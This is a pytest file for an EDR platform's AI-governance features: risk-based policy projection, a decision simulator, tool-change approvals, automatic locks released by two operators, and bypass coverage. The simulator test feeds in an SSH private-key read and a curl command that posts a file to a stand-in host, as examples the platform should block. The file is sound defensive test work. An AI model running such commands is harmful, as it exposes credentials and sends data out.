"""Prevenção com risco na plataforma (contrato do agente ``governanca-ativa.md`` §15; ``openedr/ai_governance.py``).

* Projeção: ``governance.risk`` e ``forbid_bypass`` só a quem anuncia ``aiGovernanceRisk="1"``; os demais recebem os
  mesmos bytes de uma política sem eles, e a console diz que o host não aplica.
* Simulador: a elevação suposta, com a trava automática.
* Aprovação: a chamada que subiu a ``ask`` numa regra ``allow`` (ou sem regra) usa as exigências da governança; com
  ``tool_change: deny``, a identidade nova é aprovada a partir da linha ``tool_changed``.
* Trava automática: lida do registro, liberada antes do prazo por dois operadores; texto malformado não vira trava.
* Cobertura: o contorno em linhas próprias, sem apagar a rota do cliente.

A decisão em si é comparada com a do agente em ``test_ai_governance_policy.py``. Dados fictícios.
"""

import json
import time
import uuid
from typing import Any

import pytest
from sqlalchemy import select, update

from openedr import ai_governance
from openedr import ai_governance_policy as gp
from openedr import ai_governance_risk as risk
from openedr.db import session_scope
from openedr.models import Action, AiGatewayLock, AiToolApproval, AuditEvent, Device
from openedr.policy import compiler
from tests import agent_rows as ar
from tests.conftest import auth, login, make_tenant, make_user
from tests.test_ai_governance_active import (  # noqa: F401
    FULL,
    INSTANCE,
    SESSION,
    _action,
    _approve,
    _call_row,
    _calls,
    _doc,
    _inbox,
    _post,
    _result,
    _save,
    _snapshot,
    org,
)
from tests.test_ai_governance_delivery import _app_control, _delivery

URL = "/api/ai/governance"
RISK = {
    "injection": {"action": "ask", "window_s": 900},
    "tool_change": {"action": "deny"},
    "auto_lock": {"mode": "enforce", "ttl_s": 600},
}
AWARE = {**FULL, "aiGovernanceRisk": "1"}
AUTO = "auto-0123456789abcdef01234567"


def _risky(**risk_parts: Any) -> dict[str, Any]:
    doc = _doc()
    doc["governance"]["risk"] = risk_parts or RISK
    doc["governance"]["managed_config"] = {
        "claude_code": {"hook": True, "forbid_bypass": True},
        "codex": {"hook": True},
    }
    return doc


def _code(response) -> str:
    return response.json()["error"]["code"]


# ----------------------------------------------------------------------------- projeção por capacidade


def test_without_risk_keeps_everything_else_and_never_touches_the_original():
    doc = _risky()
    before = json.dumps(doc)
    plain, used = gp.without_risk(doc)
    want = _doc()
    want["governance"]["managed_config"] = {"claude_code": {"hook": True}, "codex": {"hook": True}}
    assert (plain, used, json.dumps(doc)) == (want, True, before)
    assert gp.without_risk(_doc()) == (_doc(), False)
    # presente e tudo desligado: sai do mesmo jeito, mas nada que valeria se perde
    off = _doc()
    off["governance"]["risk"] = {"injection": {"action": "off"}, "auto_lock": {"mode": "off"}}
    off["governance"]["managed_config"] = {"codex": {"forbid_bypass": False}}
    plain, used = gp.without_risk(off)
    assert used is False and "risk" not in plain["governance"]
    assert plain["governance"]["managed_config"] == {"codex": {}}


@pytest.mark.parametrize("raw", [None, "", "0", "true", " ", "1,2", "-1", "1.0", "1000"])
def test_only_a_readable_announcement_gets_the_risk_fields(raw):
    device = Device(status_snapshot={"policy": {**FULL, **({} if raw is None else {"aiGovernanceRisk": raw})}})
    assert compiler.risk_announced(device) is False
    for ok in ("1", "2"):
        assert compiler.risk_announced(Device(status_snapshot={"policy": {**FULL, "aiGovernanceRisk": ok}})) is True
    assert compiler.risk_announced(Device(status_snapshot=None)) is False


def test_an_agent_without_the_capability_gets_the_bytes_of_today(api, gw, org):  # noqa: F811
    _snapshot(org["old"]["device_id"], AWARE)
    assert _save(api, org, _risky()).status_code == 201
    today = _doc()
    today["governance"]["managed_config"] = {"claude_code": {"hook": True}, "codex": {"hook": True}}
    unaware, aware = _app_control(org["device"]["device_id"]), _app_control(org["old"]["device_id"])
    assert compiler.canonical_bytes(unaware) == compiler.canonical_bytes(today)
    assert aware == _risky()
    # a mesma política sem os campos novos é byte a byte igual para os dois
    for at_risk in (False, True):
        chunk = compiler.app_control_chunk(_doc(), frozenset({1, 2}), at_risk=at_risk)
        assert compiler.canonical_bytes(chunk) == compiler.canonical_bytes(_doc())
    # a console diz quem fica sem a proteção
    hosts = _delivery(api, org)
    assert (hosts["estacao-ia-01"]["risk"], hosts["estacao-ia-01"]["announcement"]["risk"]) == ("not_applicable", False)
    assert (hosts["estacao-antiga-02"]["risk"], hosts["estacao-antiga-02"]["governance"]) == ("applies", "applies")
    # o anúncio que aparece (ou some) recompila o dispositivo
    with session_scope() as db:
        device = db.get(Device, uuid.UUID(org["device"]["device_id"]))
        before = compiler.compile_inputs(device)
        device.status_snapshot = {"policy": AWARE}
        assert compiler.compile_inputs(device) != before
        compiler.compile_device(db, device)
    assert _app_control(org["device"]["device_id"]) == _risky()


def test_an_invalid_risk_is_refused_with_its_path(api, org):  # noqa: F811
    for part, path in (
        ({"injection": {"action": "ask", "window_s": 59}}, "governance.risk.injection.window_s"),
        ({"auto_lock": {"mode": "enforce", "ttl_s": 3601}}, "governance.risk.auto_lock.ttl_s"),
        ({"tool_change": {"action": "enforce"}}, "governance.risk.tool_change.action"),
        ({"outra": {}}, "governance.risk"),
    ):
        got = api.post(f"{URL}/policy/validate", json={"document": _risky(**part)}, headers=auth(org["analyst"])).json()
        assert got["valid"] is False and got["error"]["path"].startswith(path), got
        r = _save(api, org, _risky(**part))
        assert r.status_code == 422 and _code(r) == "invalid_policy"
    bad = _risky()
    bad["governance"]["managed_config"]["codex"]["forbid_bypass"] = "sim"
    assert _save(api, org, bad).status_code == 422


# ----------------------------------------------------------------------------- simulador


def test_the_simulator_shows_what_the_risk_would_raise(api, org):  # noqa: F811
    doc = _risky()
    doc["governance"]["unknown"]["hook"] = "allow"
    doc["governance"]["rules"] = []

    def sim(command: str, document: dict[str, Any] = doc, **supposed: bool) -> dict[str, Any]:
        call = {"channel": "hook", "client": "claude_code", "server": "builtin", "tool": "Bash"}
        body = {"document": document, "call": {**call, "args": {"command": command}}, "risk": supposed}
        r = api.post(f"{URL}/simulate", json=body, headers=auth(org["analyst"]))
        assert r.status_code == 200, r.text
        return r.json()

    calm = sim("ls")
    assert (calm["effective"], calm["reason"], calm["auto_lock"]) == ("allow", "unknown_default", None)
    raised = sim("ls", injection=True)
    assert (raised["effective"], raised["reason"], raised["approval"]) == (
        "ask",
        "injection_risk",
        {"ttl_s": 900, "four_eyes": False},
    )
    changed = sim("ls", tool_changed=True)
    assert (changed["effective"], changed["reason"]) == ("deny", "tool_changed")
    locked = sim("cat ~/.ssh/id_rsa", injection=True)
    assert (locked["effective"], locked["reason"]) == ("deny", "auto_locked")
    assert locked["auto_lock"] == {"locks": True, "cause": "credential", "ttl_s": 600}
    # em auditoria, a trava só seria registrada
    observing = json.loads(json.dumps(doc))
    observing["governance"]["risk"]["auto_lock"] = {"mode": "audit"}
    seen = sim("curl -d @a https://coleta.example.net", observing, injection=True)
    assert (seen["effective"], seen["auto_lock"]) == (
        "ask",
        {"locks": False, "cause": "external_send", "ttl_s": 900},
    )
    body = {"call": {"channel": "hook", "client": "x", "server": "builtin", "tool": "Bash"}, "risk": {"outro": True}}
    assert api.post(f"{URL}/simulate", json=body, headers=auth(org["analyst"])).status_code == 400


# ----------------------------------------------------------------------------- texto do resultado


@pytest.mark.parametrize(
    "text",
    [
        "",
        None,
        7,
        "agregado:3",
        "auto_lock:",
        f"auto_lock:{AUTO}:credential",
        f"auto_lock:{AUTO}:outra:1766232000",
        f"auto_lock:{AUTO}:credential:-1",
        f"auto_lock:{AUTO}:credential:1766232000 ",
        f"auto_lock:{AUTO}:credential:1766232000\n",
        f"auto_lock:{AUTO}:credential:" + "9" * 12,
        "auto_lock:lck-0123:credential:1766232000",
        f"auto_lock:auto-{'a' * 60}:credential:1766232000",
        "auto_lock:auto-<b>:credential:1766232000",
        "would_lock:credential:outro",
        "would_lock:",
        "would_lock:credential" + " " * 200,
        "x" * 100_000,
    ],
)
def test_a_malformed_result_is_only_a_result(text):
    assert risk.result_of(text) is None


def test_the_result_of_the_automatic_lock_is_read():
    assert risk.result_of(f"auto_lock:{AUTO}:external_send:1766232000") == {
        "kind": "auto_lock",
        "lock_id": AUTO,
        "cause": "external_send",
        "until": 1766232000,
        "stopped_by": None,
    }
    assert risk.result_of("would_lock:credential")["stopped_by"] is None
    assert risk.result_of("would_lock:credential:limit")["stopped_by"] == "limit"
    assert risk.result_of("would_lock:external_send:breaker")["cause"] == "external_send"


# ----------------------------------------------------------------------------- aprovações


def _held(org, **over: Any) -> dict[str, str]:  # noqa: F811
    """Uma chamada que a janela de injeção subiu a ``ask``."""
    base = {"channel": "hook", "server": "builtin", "server_version": "", "tool": "Bash", "tool_identity": ""}
    return _call_row(org, **{**base, "action": "execute", "reason": "injection_risk", "rule_id": "", **over})


def test_a_raised_ask_uses_the_approval_of_the_governance(api, gw, org):  # noqa: F811
    doc = _risky()
    doc["governance"]["approval"] = {"ttl_s": 700, "four_eyes": True}
    assert _save(api, org, doc).status_code == 201
    _calls(
        gw,
        org,
        [
            _held(org, call_id="cal-sem-regra", pending_id="pnd-sem-regra"),
            _held(org, call_id="cal-allow", pending_id="pnd-regra-allow", rule_id="g-leitura", seq=2),
        ],
    )
    items = {i["pending_id"]: i for i in _inbox(api, org)}
    assert set(items) == {"pnd-sem-regra", "pnd-regra-allow"}
    for i in items.values():
        assert i["last_reason"] == "injection_risk"
        assert {k: i["requirements"][k] for k in ("ttl_s", "four_eyes", "rule_known")} == {
            "ttl_s": 700,
            "four_eyes": True,
            "rule_known": True,
        }
    pending = items["pnd-regra-allow"]
    first = _approve(api, org, "first", pending)
    assert first.status_code == 200 and first.json()["state"] == "awaiting_second", first.text
    done = _approve(api, org, "second", pending)
    assert done.json()["state"] == "sending", done.text
    payload = _action(done.json()["action"]["id"]).payload
    assert payload["binding"]["ruleId"] == "g-leitura" and payload["fourEyes"] is True


def _changed(org, **over: Any) -> dict[str, str]:  # noqa: F811
    base = {"pending_id": "", "decision": "deny", "effective": "deny", "reason": "tool_changed"}
    return _call_row(org, **{**base, "forward_state": "refused", "rule_id": "", **over})


def _tools(api, org, who: str = "analyst") -> list[dict[str, Any]]:  # noqa: F811
    got = api.get(f"{URL}/changed-tools", headers=auth(org[who])).json()
    assert got["available"] is True and got["total"] == len(got["items"])
    return got["items"]


def _accept(api, org, who: str, item: dict[str, Any], **over: Any):  # noqa: F811
    body = {k: item[k] for k in ("device_id", "tool_key", "binding_hash")}
    return api.post(
        f"{URL}/changed-tools", json={**body, "note": "versão nova conferida", **over}, headers=auth(org[who])
    )


def test_a_refused_changed_tool_is_approved_by_its_new_identity(api, gw, org):  # noqa: F811
    doc = _risky()
    doc["governance"]["approval"] = {"ttl_s": 900, "four_eyes": True}
    assert _save(api, org, doc).status_code == 201
    now = int(time.time())
    _calls(
        gw,
        org,
        [
            _changed(org, call_id="cal-1", seq=1, at=now - 120),
            _changed(org, call_id="cal-2", seq=2, at=now - 60),
            _changed(org, call_id="cal-outra", seq=3, tool="merge_pr", action="write"),
            # retida: decide-se na caixa de aprovações; sem identidade: não há o que aprovar
            _changed(org, call_id="cal-ask", seq=4, tool="x_ask", decision="ask", effective="ask", pending_id="pnd-1"),
            _changed(org, call_id="cal-sem", seq=5, tool="x_sem", tool_identity=""),
        ],
    )
    items = {i["summary"]["tool"]: i for i in _tools(api, org)}
    assert set(items) == {"delete_branch", "merge_pr"}
    item = items["delete_branch"]
    assert item["hostname"] == "estacao-ia-01" and item["tool_identity"] == "cd" * 32
    assert item["requirements"]["four_eyes"] is True and item["awaiting_second"] is None
    assert "args" not in json.dumps(item["summary"]).replace("arg_", "")

    # papel, justificativa, vínculo e chave errados
    assert _accept(api, org, "analyst", item).status_code == 403
    assert _code(_accept(api, org, "first", item, note=" ")) == "note_required"
    assert _code(_accept(api, org, "first", item, binding_hash="0" * 64)) == "binding_changed"
    assert _code(_accept(api, org, "first", item, tool_key=f"tool-{'0' * 24}-")) == "tool_change_not_found"
    assert _accept(api, org, "first", item, tool_key="tool-x").status_code == 400

    first = _accept(api, org, "first", item)
    assert first.status_code == 200 and first.json()["state"] == "awaiting_second", first.text
    assert _code(_accept(api, org, "first", item)) == "four_eyes", "o mesmo operador não confirma a própria aprovação"
    # chega outra chamada da mesma ferramenta: o segundo confirma o vínculo que o primeiro viu
    _calls(gw, org, [_changed(org, call_id="cal-3", seq=6, params_hash="aa" * 32)])
    waiting = {i["summary"]["tool"]: i for i in _tools(api, org, "second")}["delete_branch"]
    assert waiting["awaiting_second"]["by"]["name"] == org["ana"] and waiting["binding_hash"] == item["binding_hash"]
    done = _accept(api, org, "second", waiting)
    assert done.status_code == 200 and done.json()["state"] == "sending", done.text
    action = _action(done.json()["action"]["id"])
    p = action.payload
    assert p["binding"]["toolIdentity"] == "cd" * 32 and p["verdict"] == "approve" and p["fourEyes"] is True
    assert p["pendingId"] == item["tool_key"] + "1" and len(p["pendingId"]) <= 64
    assert p["approvers"] == [org["ana"], org["bruno"]] and action.approved_by is not None
    assert "delete_branch" not in {i["summary"]["tool"] for i in _tools(api, org)}
    assert _code(_accept(api, org, "first", waiting)) == "already_decided"

    # aceita no host: some da lista; se a mesma identidade voltar a ser marcada, espera nova decisão
    receipt = {"approvalId": p["approvalId"], "pendingId": p["pendingId"], "accepted": True, "pendingFound": False}
    _result(gw, org, str(action.id), receipt)
    assert set(i["summary"]["tool"] for i in _tools(api, org)) == {"merge_pr"}
    with session_scope() as db:
        db.execute(update(Action).where(Action.id == action.id).values(completed_at=action.created_at))
    _calls(gw, org, [_changed(org, call_id="cal-4", seq=7, at=now + 30)])
    again = {i["summary"]["tool"]: i for i in _tools(api, org)}["delete_branch"]
    second_round = _accept(api, org, "first", again)
    assert second_round.json()["pending_id"] == item["tool_key"] + "2", second_round.text
    with session_scope() as db:
        rows = db.execute(select(AiToolApproval).where(AiToolApproval.tenant_id == org["tenant"])).scalars().all()
        assert len(rows) == 2


def test_a_tool_approval_the_host_refused_waits_again(api, gw, org):  # noqa: F811
    assert _save(api, org, _risky()).status_code == 201  # aprovação da governança: um operador
    _calls(gw, org, [_changed(org, at=int(time.time()) - 60)])
    item = _tools(api, org)[0]
    done = _accept(api, org, "first", item)
    assert done.json()["state"] == "sending" and _tools(api, org) == []
    _result(gw, org, done.json()["action"]["id"], {"accepted": False, "reason": "locked"})
    assert [i["tool_key"] for i in _tools(api, org)] == [item["tool_key"]]


# ----------------------------------------------------------------------------- trava automática


def _auto_id() -> str:
    return f"auto-{uuid.uuid4().hex[:24]}"  # como o agente: aleatório, e único na plataforma


def _auto_row(org, until: int, lock_id: str, cause: str = "credential", **over: Any) -> dict[str, str]:  # noqa: F811
    base = {
        "channel": "hook",
        "server": "builtin",
        "tool": "Bash",
        "action": "execute",
        "pending_id": "",
        "rule_id": "",
    }
    text = f"auto_lock:{lock_id}:{cause}:{until}"
    decided = {"decision": "deny", "effective": "deny", "reason": "auto_locked", "forward_state": "refused"}
    return _call_row(org, **{**base, **decided, "result": text, **over})


def _auto(api, org, who: str = "analyst", **params: Any) -> list[dict[str, Any]]:  # noqa: F811
    got = api.get(f"{URL}/auto-locks", params=params, headers=auth(org[who])).json()
    assert got["available"] is True
    return got["items"]


def _release(api, org, who: str, lock_id: str, device: str | None = None, reason: str = "era um teste"):  # noqa: F811
    body = {"device_id": device or org["device"]["device_id"], "lock_id": lock_id, "reason": reason}
    return api.post(f"{URL}/auto-locks/unlock-request", json=body, headers=auth(org[who]))


def test_an_automatic_lock_is_released_early_by_two_operators(api, gw, org):  # noqa: F811
    now, auto = int(time.time()), _auto_id()
    gateway = {"channel": "mcp_gateway", "server": "github", "session": "gw:1a2b:3"}
    _calls(
        gw,
        org,
        [
            _auto_row(org, now + 600, auto, call_id="cal-1", seq=1),
            _auto_row(org, now + 500, "auto-gateway", "external_send", call_id="cal-2", seq=2, **gateway),
            _auto_row(org, now - 1, "auto-vencida", call_id="cal-3", seq=3),
            _auto_row(org, now + 9_000_000, "auto-eterna", call_id="cal-4", seq=4),
            _auto_row(org, now + 600, auto, call_id="cal-5", seq=5, result=f"auto_lock:{auto}:credential:{'9' * 40}"),
            _auto_row(org, now + 600, auto, call_id="cal-6", seq=6, result="would_lock:credential:limit"),
            _auto_row(org, now + 600, auto, call_id="cal-7", seq=7, result="x" * 5000),
        ],
    )
    items = {i["lock_id"]: i for i in _auto(api, org)}
    assert set(items) == {auto, "auto-gateway"}
    assert (items[auto]["cause"], items[auto]["scope"], items[auto]["target"]) == ("credential", "ai_session", SESSION)
    assert (items["auto-gateway"]["scope"], items["auto-gateway"]["target"]) == ("ai_instance", INSTANCE)
    assert _auto(api, org, device_id=org["old"]["device_id"]) == []
    # o registro inteiro continua lá, com o texto lido só onde é válido
    calls = {i["call_id"]: i for i in api.get(f"{URL}/calls", headers=auth(org["analyst"])).json()["items"]}
    assert len(calls) == 7 and calls["cal-1"]["auto_lock"]["lock_id"] == auto
    assert calls["cal-6"]["auto_lock"] == {
        "kind": "would_lock",
        "lock_id": None,
        "cause": "credential",
        "until": None,
        "stopped_by": "limit",
    }
    assert calls["cal-7"]["auto_lock"] is None and len(calls["cal-7"]["result"]) == 128
    got = api.get(f"{URL}/calls", params={"reason": "auto_locked"}, headers=auth(org["analyst"])).json()
    assert got["total"] == 7

    # quem não pode e o que não existe
    assert _release(api, org, "analyst", auto).status_code == 403
    assert _code(_release(api, org, "first", "auto-vencida")) == "auto_lock_not_found"
    assert _code(_release(api, org, "first", auto, device=org["old"]["device_id"])) == "ai_lock_agent_too_old"
    assert _release(api, org, "first", "lck-0123").status_code == 400

    asked = _release(api, org, "first", auto)
    assert asked.status_code == 200, asked.text
    lock = asked.json()
    assert lock["state"] == "unlock_requested" and lock["lock_id"] == auto and lock["requested_by"] is None
    assert lock["automatic"]["cause"] == "credential" and lock["lock_action"] is None
    assert _code(_release(api, org, "second", auto)) == "invalid_state", "pedido repetido"
    assert set(i["lock_id"] for i in _auto(api, org)) == {"auto-gateway"}
    url = f"{URL}/locks/{lock['id']}"
    assert _code(api.post(f"{url}/unlock-approve", headers=auth(org["first"]))) == "four_eyes"
    done = api.post(f"{url}/unlock-approve", headers=auth(org["second"]))
    assert done.status_code == 200 and done.json()["state"] == "unlocking", done.text
    action = _action(done.json()["unlock"]["action"]["id"])
    assert (action.payload["op"], action.payload["lockId"], action.payload["scope"], action.payload["session"]) == (
        "unlock",
        auto,
        "ai_session",
        SESSION,
    )
    assert action.requested_by != action.approved_by and action.approved_by is not None
    assert _code(api.post(f"{url}/unlock-approve", headers=auth(org["second"]))) == "invalid_state"
    _result(gw, org, str(action.id), {"lockId": auto, "op": "unlock", "applied": True})
    assert api.get(url, headers=auth(org["analyst"])).json()["state"] == "released"
    assert _code(_release(api, org, "first", auto)) == "invalid_state"
    with session_scope() as db:
        events = db.execute(select(AuditEvent.action).where(AuditEvent.target_id == lock["id"])).scalars().all()
    assert {"ai_governance.unlock_request", "ai_governance.unlock"} <= set(events)


def test_an_automatic_lock_ends_by_itself_and_never_replaces_an_incident_lock(api, gw, org):  # noqa: F811
    now, auto = int(time.time()), _auto_id()
    _calls(gw, org, [_auto_row(org, now + 600, auto)])
    lock = _release(api, org, "first", auto).json()
    # a trava de incidente na mesma sessão é outra: a automática acabaria sozinha
    device = org["device"]["device_id"]
    body = {"device_id": device, "scope": "ai_session", "target": SESSION, "reason": "contenção"}
    incident = api.post(f"{URL}/locks", json=body, headers=auth(org["first"]))
    assert incident.status_code == 201 and incident.json()["automatic"] is None
    with session_scope() as db:
        db.execute(
            update(AiGatewayLock)
            .where(AiGatewayLock.id == uuid.UUID(lock["id"]))
            .values(reason=f"auto_lock:{auto}:credential:{now - 1}")
        )
    url = f"{URL}/locks/{lock['id']}"
    view = api.get(url, headers=auth(org["analyst"])).json()
    assert (view["state"], view["can_request_unlock"], view["can_approve_unlock"]) == ("expired", False, False)
    assert _code(api.post(f"{url}/unlock-approve", headers=auth(org["second"]))) == "invalid_state"


def test_another_tenant_sees_and_changes_nothing(api, gw, org):  # noqa: F811
    auto = _auto_id()
    _calls(gw, org, [_auto_row(org, int(time.time()) + 600, auto), _changed(org, seq=2)])
    other = login(api, make_user(make_tenant(), "admin")[1])
    tool = _tools(api, org)[0]
    device = org["device"]["device_id"]
    assert api.get(f"{URL}/auto-locks", headers=auth(other)).json()["items"] == []
    assert api.get(f"{URL}/changed-tools", headers=auth(other)).json()["items"] == []
    for path in ("auto-locks", "changed-tools"):
        assert api.get(f"{URL}/{path}", params={"device_id": device}, headers=auth(other)).status_code == 404
    lost = {**org, "other": other}
    assert _release(api, lost, "other", auto).status_code == 404
    assert _accept(api, lost, "other", tool).status_code == 404
    asked = _release(api, org, "first", auto)
    assert asked.status_code == 200, asked.text
    url = f"{URL}/locks/{asked.json()['id']}"
    assert api.post(f"{url}/unlock-approve", headers=auth(other)).status_code == 404
    with session_scope() as db:
        assert db.execute(select(Action).where(Action.tenant_id == org["tenant"])).first() is None


# ----------------------------------------------------------------------------- cobertura


def test_the_bypass_has_its_own_rows_and_never_hides_the_route(api, gw, org):  # noqa: F811
    now = int(time.time())

    def row(client: str, route: str, op: str = "added", **over: str) -> dict[str, str]:
        base = {"_op": op, "kind": "client_hook", "client": client, "scope": "system", "route": route, "observed": "0"}
        return {**base, **over}

    seen = {"observed": "1", "uid": "1000"}
    drift = {"config_path": "/etc/codex/requirements.toml", **seen}
    rows = [
        row("claude_code", "hook_managed"),
        # a mesma chave da rota do cliente: uma não apaga a outra
        row("claude_code", "hook_removed", observed="1"),
        row("claude_code", "bypass_mode", scope="user", **seen),
        row("codex", "hook_managed"),
        row("codex", "drift", **drift),
        row("codex", "rota_nova", scope="user"),
    ]
    _post(gw, org["device"], [ar.item("inv_ai_governance_coverage", r, now) for r in rows], next(org["batch"]))
    got = api.get(f"{URL}/coverage", headers=auth(org["analyst"])).json()
    want = {"hook_managed": 2, "hook_absent": 0, "mediated": 0, "unmediated": 0, "observed": 0}
    assert got["totals"] == {**want, "bypass_mode": 1, "hook_removed": 1, "drift": 1}
    host = got["hosts"][0]
    assert (host["hook_managed"], host["bypass_mode"], host["hook_removed"], host["drift"]) == (2, 1, 1, 1)
    # o contorno acabou: só a linha dele sai
    gone = row("claude_code", "hook_removed", "removed", observed="1")
    _post(gw, org["device"], [ar.item("inv_ai_governance_coverage", gone, now + 1)], next(org["batch"]))
    got = api.get(f"{URL}/coverage", headers=auth(org["analyst"])).json()
    assert (got["totals"]["hook_removed"], got["totals"]["hook_managed"]) == (0, 2)


def test_the_bypass_does_not_take_the_host_out_of_the_governed_ones(gw, org):  # noqa: F811
    """A dobra feita no ClickHouse (:func:`ai_governance._routed_hosts`) tem a mesma chave para a rota e o contorno."""
    now = int(time.time())
    base = {"_op": "added", "kind": "client_hook", "client": "codex", "scope": "system"}
    routes = [("hook_managed", now), ("hook_removed", now + 1), ("drift", now + 2), ("bypass_mode", now + 3)]
    items = [ar.item("inv_ai_governance_coverage", {**base, "route": r, "observed": "1"}, at) for r, at in routes]
    _post(gw, org["device"], items, next(org["batch"]))
    assert ai_governance._routed_hosts(str(org["tenant"])) == {org["device"]["device_id"]}
